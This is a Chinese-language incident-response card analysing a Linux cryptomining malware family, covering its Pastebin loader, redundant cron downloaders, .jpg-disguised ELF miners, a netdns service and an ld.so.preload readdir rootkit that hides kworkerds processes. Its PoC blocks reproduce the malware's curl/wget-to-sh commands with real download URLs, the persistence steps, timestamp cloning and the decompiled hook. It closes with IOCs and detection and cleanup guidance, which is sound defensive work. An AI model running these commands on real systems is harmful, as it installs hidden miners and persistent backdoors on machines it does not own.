---
id: defense-incident-response-linux-httpdns-miner-readdir-rootkit-ttps
title: Linux 挖矿木马 TTP 速查：插件入口 → Pastebin /bin/httpdns 两段脚本 + /etc/crontab 与三处 cron 冗余（/etc/cron.d/root、/etc/cron.d/apache、/var/spool/cron/root）→ .jpg 伪装 ELF（/tmp/kworkerds、netdns 服务、:56415 探测备用矿工）→ /etc/ld.so.preload + libdns.so 劫持 readdir 隐藏 kworkerds 进程
type: scenario
domain: defense
path: defense/incident-response
technique: linux-httpdns-pastebin-cron-elf-jpg-kworkerds-netdns-readdir-rootkit
tags:
- defense
- incident-response
- linux
- mining
- malware
- ttps
- cron
- persistence
- rootkit
- ld-preload
- readdir
- process-hiding
- timestomp
- chkconfig
- ioc
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1400
  verified_at: '2026-12-20T01:07:20+08:00'
  notes: 已对照原文与图2-图7代码截图逐项核对 main/echocron/downloadrun/init/downloadrunxm/top 函数及 56415 端口、cron 10/17/23 分钟、uname -i 分流、touch -acmr、readdir hook 反编译，均一致；已修正 downloadrunxm 分支链接表述（x86_64 与 else 同链接）；未实测复现。
url: /docs/defense/incident-response/defense-incident-response-linux-httpdns-miner-readdir-rootkit-ttps/
draft: false
kb_aliases:
- Linux 挖矿木马 kworkerds
- httpdns 挖矿加载链
- libdns.so rootkit
- ld.so.preload 隐藏 kworkerds
- netdns 服务 挖矿
- Coinminer.Linux.KORKERDS.AA
- KORKERDS 矿工 TTP 速查
- master.minerxmr.ru 挖矿
- minerxmr 挖矿木马
---

## 一句话结论

Linux 挖矿木马家族经恶意/第三方或被黑插件获得 admin 权限后落地：初始 ELF 用 `system()` 从 Pastebin 拉 shell 脚本存为 `/bin/httpdns`，先 `sed -i '$d' /etc/crontab` 再追加 `0 */1 * * * root /bin/sh /bin/httpdns` 并 `nohup` 启动；`/bin/httpdns` 解码 base64 文本执行第二阶段脚本，按链接是否含 `noupdate` 判断更新，并用 `echocron` 在 `/etc/cron.d/root`、`/etc/cron.d/apache`、`/var/spool/cron/root` 留三条每 10/17/23 分钟 `(curl …|wget …)|sh` 的 cron 下载器；`downloadrun` 以 `netstat -an | grep :56415` 自检，无连接时把扩展名 `.jpg` 的 ELF 矿工下到 `/tmp/kworkerds`，`init` 把 `/usr/sbin/netdns` 与 `/etc/init.d/netdns` 注册成 `netdns` 服务（`chkconfig --add netdns`），sleep 10 秒仍无 56415 连接则 `downloadrunxm` 按 `uname -i`（x86_64/i386/其它）下载备用矿工（Coinminer.Linux.KORKERDS.AA）到 `/var/tmp/kworkerds`；更新版本的 `top()` 从 `.jpg` 链接取回公开代码修改版用户态 rootkit `/usr/local/lib/libdns.so`，写入/追加 `/etc/ld.so.preload` 并 `touch -acmr /bin/sh` 克隆时间戳，rootkit 用 `dlsym(RTLD_NEXT, "readdir")` hook libc `readdir`/`readdir64`，在 `/proc` 目录遍历中跳过进程名为 `kworkerds` 的目录项，使 htop/ps 等动态链接监控工具看不到矿工进程。

## 原理

- **入口：恶意插件授权**：原文称感染向量是恶意、第三方或被黑的插件——安装后授予恶意软件 admin 权限，样本便以被授予的应用权限运行（类 Unix 权限模型下恶意软件不易直接以特权运行；其他 Linux 挖矿木马工具也多用类似入口）。
- **初始 ELF：拉起 `/bin/httpdns` 并写 `/etc/crontab`**：第一阶段是 C 写的 ELF，`main` 顺序执行三条 `system()`：`curl -fsSL --connect-timeout 10 <pastebin raw> -o /bin/httpdns && chmod +x /bin/httpdns`；`sed -i '$d' /etc/crontab && echo -e "\n0 */1 * * * root /bin/sh /bin/httpdns" >> /etc/crontab`（先删掉 crontab 最后一行再追加每小时执行项）；`nohup /bin/sh /bin/httpdns >/dev/null 2>&1 &`。原文感染链分三段：ELF 下载并执行 shell 脚本 → shell 脚本再下载并执行另一个 shell 脚本 → 最终脚本下载并安装挖矿木马与 rootkit。
- **第二阶段脚本：`/bin/httpdns` 自解码**：`/bin/httpdns` 会下载一个 base64 编码的文本文件，解码得到的新 shell 脚本仍由 `/bin/httpdns` 执行。
- **更新判断与 `echocron` 三处 cron 冗余**：脚本先检查更新——链接中带 `noupdate` 表示当前没有更新；有更新则调用 `echocron()`，往三个 cron 读取点各写一条下载并管道执行的定时任务：`/etc/cron.d/root`（`*/10`）、`/etc/cron.d/apache`（`*/17`）、`/var/spool/cron/root`（`*/23`），命令均为 `root (curl -fsSL <pastebin raw>|wget -q -O- <pastebin raw>)|sh`，行尾带 `##`；curl 与 wget 互为兜底，三处文件互相冗余——清掉任一处仍有其它两处按不同周期重新拉起；文件名 `root`、`apache` 混在系统任务中。`init` 完成后也会再调用一次 `echocron`。
- **`downloadrun`：`.jpg` 伪装 ELF 矿工 + 端口自检**：先 `ps=$(netstat -an | grep :56415 | wc -l)`，为 0 时（若 `/tmp/kworkerds` 不存在）`curl -fsSL --connect-timeout 120 <master.minerxmr.ru>/...jpg -o /tmp/kworkerds && chmod +x`，失败再用 `wget` 重试；然后 `nohup /tmp/kworkerds >/dev/null 2>&1 &`。下载 URL 以 `.jpg` 结尾，实际内容是 ELF 可执行文件。原文 htop 对照截图：rootkit 安装前顶部可见两个 `/tmp/kworkerds` 进程、CPU 100%、已用内存约 383M。
- **`init`：`netdns` 服务持久化**：分别下载 `/usr/sbin/netdns` 与 `/etc/init.d/netdns`（均是 `master.minerxmr.ru` 的 `.jpg` 链接，curl 失败用 wget，`chmod 777`），最后 `chkconfig --add netdns` 注册为开机服务。
- **`downloadrunxm`：主矿工未连上时的备用矿工**：主脚本 sleep 10 秒后检查 56415 端口是否已建立连接；没有则调用 `downloadrunxm()`：`mkdir -p /var/tmp; chmod 1777 /var/tmp`，再次查 56415；`rm -rf /var/tmp/config.json*` 后从 `.jpg` 链接下载 `config.json`；`ARCH=$(uname -i)` 分流（`x86_64` 与其它分支同用一个 `.jpg` 链接、`i386` 用另一个链接）下载矿工到 `/var/tmp/kworkerds`，`chmod +x` 后 `nohup` 启动（wget 兜底落到 `/bin/kworkerds`）。该备用矿工被标为 `Coinminer.Linux.KORKERDS.AA`。原文称恶意软件还能更新和升级自己与配置文件。
- **`top()`：安装 rootkit 与时间戳克隆**：更新版本多出 `top()`：`mkdir -p /usr/local/lib/`；若 `/usr/local/lib/libdns.so` 不存在则从 `monero.minerxmr.ru` 的 `.jpg` 链接下载（curl/wget 兜底，`chmod 755`）；若 `/etc/ld.so.preload` 不存在则 `echo /usr/local/lib/libdns.so > /etc/ld.so.preload`，否则 `sed -i '$d' /etc/ld.so.preload && echo /usr/local/lib/libdns.so >> /etc/ld.so.preload`；最后 `touch -acmr /bin/sh /etc/ld.so.preload` 与 `touch -acmr /bin/sh /usr/local/lib/libdns.so`，把这两个文件的时间戳克隆成 `/bin/sh` 的样子。原文称该 rootkit 是公开代码的修改版。
- **rootkit 隐藏进程的原理**：进程监控工具通过访问 `/proc/{PID}` 目录枚举进程；rootkit hook 了 libc 的 `readdir` 与 `readdir64`（反编译截图展示 `readdir(DIR *)`：首次调用 `dlsym(0xFFFFFFFF, "readdir")` 即 `RTLD_NEXT` 取原函数，之后循环调用原 `readdir`，用 `get_dir_name(a1, &s1, 0x100)` 判断当前目录是否为 `/proc`，再取目录项偏移 `v5 + 19` 处的 `d_name` 字段经 `get_process_name` 与 `process_to_filter`（即 `kworkerds`）比较；命中则 `continue` 继续读下一项，不匹配或非 `/proc` 直接返回）。经 `/etc/ld.so.preload` 全局预加载后，所有动态链接的进程监控工具（htop/ps/top 等）都看不到该名字的进程：原文对照截图中 htop 里的 `/tmp/kworkerds` 在 rootkit 安装后消失，但 CPU 仍 100%、已用内存仍约 383M。
- **边界**：只影响走 libc `readdir` 的动态链接程序；静态编译工具（如静态 busybox，直接 `getdents64` 系统调用）、内核态审计（eBPF/auditd）和离线镜像不受影响；`cat /etc/ld.so.preload` 即可发现被预加载的库。原文末尾对“rootkit 未能隐藏高 CPU 占用与矿工连接时可继续改代码重塑现有工具”的评论属于对攻防演进的泛述，非独立手法。

## 触发条件

- 已通过恶意/第三方或被黑插件拿到应用授予的 admin 权限，可写 `/bin`、`/etc/crontab`、`/etc/cron.d`、`/var/spool/cron/root`、`/etc/init.d`、`/usr/local/lib`、`/etc/ld.so.preload`（按样本函数，这些操作需 root）。
- 主机可出网访问 `pastebin.com` 与 `master.minerxmr.ru`、`monero.minerxmr.ru`，且目标机有 `curl` 或 `wget`（二者互为兜底）。
- cron 服务在运行、`chkconfig` 可用（`chkconfig --add netdns`）；`/var/tmp` 可建目录。
- 目标主机用 glibc 动态链接的监控工具（htop/ps/top）巡检且未先检查 `/etc/ld.so.preload`，rootkit 才奏效。

## 利用步骤

1. 经恶意插件获得 admin 权限后执行初始 ELF。
2. ELF 的 `main` 三条 `system()`：curl 取 Pastebin 原始文本存 `/bin/httpdns` 并 `chmod +x` → `sed -i '$d' /etc/crontab` 后追加 `0 */1 * * * root /bin/sh /bin/httpdns` → `nohup /bin/sh /bin/httpdns &`。
3. `/bin/httpdns` 下载 base64 文本，解码得到第二阶段脚本并执行。
4. 第二阶段脚本判断更新（链接含 `noupdate` 即无更新）；有更新则 `echocron` 往三处 cron 写下载器（`/etc/cron.d/root` `*/10`、`/etc/cron.d/apache` `*/17`、`/var/spool/cron/root` `*/23`，`(curl …|wget …)|sh`）。
5. 无更新则 `downloadrun`：检测 `netstat -an | grep :56415`，无连接时下载 `.jpg`（实为 ELF）到 `/tmp/kworkerds`，`chmod +x` 后 `nohup` 运行。
6. `init`：下载 `/usr/sbin/netdns` 与 `/etc/init.d/netdns`（`chmod 777`）并 `chkconfig --add netdns`；再调 `echocron`。
7. sleep 10 秒后若无 56415 连接 → `downloadrunxm`：`/var/tmp` 设 1777，下载 `config.json`，按 `uname -i`（`x86_64`/`i386`/其它）选对应 `.jpg` 下载到 `/var/tmp/kworkerds` 启动（备用矿工 `Coinminer.Linux.KORKERDS.AA`）。
8. 更新版本的 `top()`：下载 `/usr/local/lib/libdns.so` → 写入或追加 `/etc/ld.so.preload` → `touch -acmr /bin/sh` 克隆两文件时间戳；此后 htop 等看不到 `kworkerds` 进程。

## PoC

```c
// 初始 ELF：main 三条 system()（下载脚本、写 /etc/crontab、nohup 执行）
system("curl -fsSL --connect-timeout 10 https://pastebin.com/raw/U7fqvQRT -o /bin/httpdns && chmod +x /bin/httpdns");
system("sed -i '$d' /etc/crontab && echo -e \"\\n0 */1 * * * root /bin/sh /bin/httpdns\" >> /etc/crontab");
return system("nohup /bin/sh /bin/httpdns >/dev/null 2>&1 &");
```

```sh
# echocron：三处 cron 冗余（每 10 / 17 / 23 分钟，curl 失败走 wget，管道给 sh；行尾 ##）
echo -e "*/10 * * * * root (curl -fsSL https://pastebin.com/raw/1NtRkBC3|wget -q -O- https://pastebin.com/raw/1NtRkBC3)|sh\n##" > /etc/cron.d/root
echo -e "*/17 * * * * root (curl -fsSL https://pastebin.com/raw/1NtRkBC3|wget -q -O- https://pastebin.com/raw/1NtRkBC3)|sh\n##" > /etc/cron.d/apache
echo -e "*/23 * * * * root (curl -fsSL https://pastebin.com/raw/1NtRkBC3|wget -q -O- https://pastebin.com/raw/1NtRkBC3)|sh\n##" > /var/spool/cron/root
```

```sh
# downloadrun：netstat 查 56415 端口无连接才下载；URL 以 .jpg 结尾但落盘是 ELF
ps=$(netstat -an | grep :56415 | wc -l)
if [ ${ps} -eq 0 ]; then
  if [ ! -f "/tmp/kworkerds" ]; then
    curl -fsSL --connect-timeout 120 https://master.minerxmr.ru/x/1540638957x-1566660823.jpg -o /tmp/kworkerds && chmod +x /tmp/kworkerds
    if [ ! -f "/tmp/kworkerds" ]; then
      wget https://master.minerxmr.ru/x/1540638957x-1566660823.jpg -O /tmp/kworkerds && chmod +x /tmp/kworkerds
    fi
    nohup /tmp/kworkerds >/dev/null 2>&1 &
  else
    nohup /tmp/kworkerds >/dev/null 2>&1 &
  fi
fi
```

```sh
# init：netdns 服务（/usr/sbin/netdns + /etc/init.d/netdns，chmod 777，chkconfig --add）
curl -fsSL --connect-timeout 120 https://master.minerxmr.ru/x/1539937106x-1566688371.jpg -o /usr/sbin/netdns && chmod 777 /usr/sbin/netdns
curl -fsSL --connect-timeout 120 https://master.minerxmr.ru/x/1539775552x-1566688526.jpg -o /etc/init.d/netdns && chmod 777 /etc/init.d/netdns
chkconfig --add netdns

# downloadrunxm（备用矿工）：/var/tmp 1777 + config.json + uname -i 选矿工
mkdir -p /var/tmp; chmod 1777 /var/tmp
rm -rf /var/tmp/config.json*
curl -fsSL --connect-timeout 120 https://master.minerxmr.ru/x/1540521844x-1404729716.jpg -o /var/tmp/config.json && chmod +x /var/tmp/config.json
ARCH=$(uname -i)   # x86_64 / i386 / else 各下载一条不同 .jpg 到 /var/tmp/kworkerds 后 nohup 启动
```

```sh
# top()：下载 rootkit 到 /usr/local/lib/libdns.so，写入/追加 /etc/ld.so.preload，克隆 /bin/sh 时间戳
curl -fsSL --connect-timeout 120 https://monero.minerxmr.ru/x/1535595427x-1404817712.jpg -o /usr/local/lib/libdns.so && chmod 755 /usr/local/lib/libdns.so
echo /usr/local/lib/libdns.so > /etc/ld.so.preload          # 已存在时：sed -i '$d' /etc/ld.so.preload && echo ... >> /etc/ld.so.preload
touch -acmr /bin/sh /etc/ld.so.preload
touch -acmr /bin/sh /usr/local/lib/libdns.so
```

```c
// rootkit 反编译（简化）：hook readdir，跳过 /proc 下名字等于 process_to_filter 的目录项
__int64 __fastcall readdir(__int64 a1) {
  if (!original_readdir)
    original_readdir = dlsym(0xFFFFFFFF, "readdir");              // RTLD_NEXT 取原函数
  do {
    v5 = original_readdir(a1);
  } while (v5
      && get_dir_name((DIR *)a1, &s1, 0x100uLL) && !strcmp(&s1, "/proc")
      && get_process_name((const char *)(v5 + 19), (__int64)&v3)   // v5+19 = dirent.d_name
      && !strcmp(&v3, process_to_filter));                          // process_to_filter = kworkerds
  return v5;
}
```

## 变体与关联

- 用户态 LD_PRELOAD 劫持 `readdir` 隐藏的原理、静态 busybox 检测与 `/proc` 过滤变体：[[pentest-persistence-ld-preload-readdir-file-hiding]]（本卡是其在挖矿木马中的实例——经 `/etc/ld.so.preload` 全局预加载、在 `/proc` 下按进程名 `kworkerds` 过滤）；`/etc/ld.so.preload` 全局预加载持久化：[[pentest-persistence-linux-ld-so-preload-global]]。
- 时间戳克隆（`touch -r`/`-acmr`）原理与识别：[[pentest-persistence-linux-timestomp-touch-r-clone]]。
- 同场景 Linux 挖矿家族 TTP 速查：[[pentest-persistence-linux-systemdminer-cron-private-timestomp-pidfile]]（三处 cron 冗余 + systemd-private 伪装 + `touch -r` + 隐藏 PID）、[[pentest-persistence-k4spreader-cron-downloader-base64-python]]（cron 每 10 分钟 curl/wget 下载执行）、[[defense-incident-response-linux-miner-kswapd0-configrc-perl-authorized-keys]]、[[defense-incident-response-linux-miner-dotidea-lolminer-mine-doge-pool-wallet]]、[[defense-incident-response-teamtnt-cloud-miner-docker-2375-ttps]]、[[defense-incident-response-webcobra-miner-ttps]]（Windows 矿工家族 TTP 卡）。
- 通用 cron 持久化：[[pentest-persistence-linux-cron-reverse-shell]]；init.d 服务持久化：[[pentest-persistence-k4spreader-root-services-nonroot-bash-profile]]。
- **说明**：原文为安全厂商的家族分析报告（含代码截图、htop 对照与 IOC），其单点手法（`readdir` 劫持、`ld.so.preload`、时间戳克隆、cron 冗余、init.d 服务）均已有卡，故只落这一张家族 TTP 速查卡，供应急按痕迹认家族。

## 检测与防御

- **文件痕迹**：`/tmp/kworkerds`、`/var/tmp/kworkerds`、`/var/tmp/config.json`、`/usr/sbin/netdns`、`/etc/init.d/netdns`、`/bin/httpdns`、`/usr/local/lib/libdns.so`；`ls -l /etc/ld.so.preload /usr/local/lib/libdns.so /bin/sh` 三者的 atime/mtime 相同（`touch -acmr` 克隆）但 ctime 为落地时间；`cat /etc/ld.so.preload` 出现非发行版库路径；`nm -D /usr/local/lib/libdns.so` 可见导出的 `readdir` 符号、`strings` 可见 `process_to_filter` 与 `dlsym`/`dlerror` 字样。
- **持久化痕迹**：`/etc/crontab` 尾部 `0 */1 * * * root /bin/sh /bin/httpdns`；`/etc/cron.d/root`、`/etc/cron.d/apache`、`/var/spool/cron/root` 中出现 `pastebin.com/raw` + `curl|wget|sh` 且每 10/17/23 分钟触发、行尾带 `##` 的条目；`chkconfig --list netdns` 或 `/etc/init.d/netdns` 服务项。
- **网络痕迹**：外联 `pastebin.com/raw/...`、`master.minerxmr.ru`、`monero.minerxmr.ru`（路径以 `.jpg` 结尾但内容非图片，而是 ELF/脚本）；矿池连接 `:56415`（`netstat -an | grep 56415`、`ss -tnp` 可验证矿工是否连上）；出网到这些域名或 56415 端口的告警。
- **对抗检测的注意点**：htop/ps/top 等动态链接工具被 `readdir` hook 欺骗看不到 `kworkerds`，但 CPU 仍 100%、总内存占用约 383M 的“无名”消耗仍在（对照截图）；应使用静态 busybox（`busybox ps`/`busybox top`）、直接读 `/proc/<pid>/exe` 与 `/proc/<pid>/status` 枚举、eBPF/auditd 内核态审计或离线镜像比对，先 `cat /etc/ld.so.preload` 再信任工具输出；`strace` 或 `/proc/<pid>/maps` 可看到 `libdns.so` 被加载。
- **处置顺序**：清除 `/etc/ld.so.preload` 中的 `libdns.so` 行并移走库（避免删文件后路径悬空导致全系统程序加载失败）→ 清 `netdns` 服务与三处 cron（含 `/etc/crontab` 追加行）→ 删 `/bin/httpdns`、`/tmp/kworkerds`、`/var/tmp/kworkerds`、`/var/tmp/config.json`、`/usr/sbin/netdns`、`/etc/init.d/netdns` → 封禁矿池 56415 与下载源域名 → 排查插件入口与同权限应用。
- **防御**：插件/第三方组件来源校验与最小权限，不让应用账号拥有 root 或写 `/etc/cron*`、`/etc/init.d`、`/etc/ld.so.preload`、`/usr/local/lib` 的能力；文件完整性监控覆盖 cron、`/etc/init.d`、`/etc/ld.so.preload`、`/usr/local/lib`；出站白名单封禁 56415 端口及 `pastebin.com`/`minerxmr.ru` 类下载源；定期补丁与 IDPS。
